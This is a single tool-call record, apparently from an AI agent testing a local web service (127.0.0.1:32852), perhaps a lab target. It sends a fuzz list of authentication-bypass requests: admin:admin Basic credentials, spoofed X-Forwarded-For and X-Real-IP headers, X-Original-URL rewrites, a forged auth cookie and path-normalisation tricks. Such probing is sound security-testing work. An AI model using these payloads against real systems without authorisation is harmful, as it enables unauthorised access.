# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":30,"packet":"{{params(packet)}}\r\n\r\n","variables":{"packet":["POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET /%69ndex.php HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET /./ HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET // HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET /index.php. HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET /INDEX.PHP HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET /index.html HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Bearer admin","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=\\r\\nX-Forwarded-For: 127.0.0.1","GET / HTTP/1.1\\r\\nHost: localhost\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nX-Original-URL: /index.php","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nX-Rewrite-URL: /index.php","GET / HTTP/1.0\\r\\nHost: 127.0.0.1:32852\\r\\n","OPTIONS / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","HEAD / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: NTLM TlRMTVNTUAAB","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Negotiate","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Basic dXNlcjpwYXNz\\r\\nCookie: auth=1","GET /index.php? HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\n","GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=\\r\\nX-Real-IP: 127.0.0.1"]}},"identifier":"bypass_variants"}
```

